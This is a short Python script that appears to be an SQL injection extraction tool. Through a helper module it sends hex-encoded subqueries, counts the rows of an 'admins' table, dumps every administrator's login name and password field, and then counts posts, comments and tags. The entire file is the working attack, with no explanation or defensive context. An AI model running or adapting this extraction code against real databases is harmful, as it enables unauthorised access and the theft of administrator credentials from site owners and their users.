# -*- coding: utf-8 -*-
from sq import scalar, blob
import binascii


def d(expr):
    h = scalar("hex(%s)" % expr)
    if h.startswith("<ERR") or h.startswith("<none"):
        return h
    try:
        return bytes.fromhex(h).decode("utf-8", "replace")
    except Exception:
        return "<raw:%s>" % h


n = scalar("(select count(*) from admins)")
print("admins count:", n)
for i in range(int(n) if n.isdigit() else 0):
    u = d("(select user_login from admins limit 1 offset %d)" % i)
    p = d("(select user_pass from admins limit 1 offset %d)" % i)
    print("[%d] %r / %r" % (i, u, p))

print()
print("posts count:", scalar("(select count(*) from posts)"))
print("comments   :", scalar("(select count(*) from comments)"))
print("tags       :", scalar("(select count(*) from tags)"))
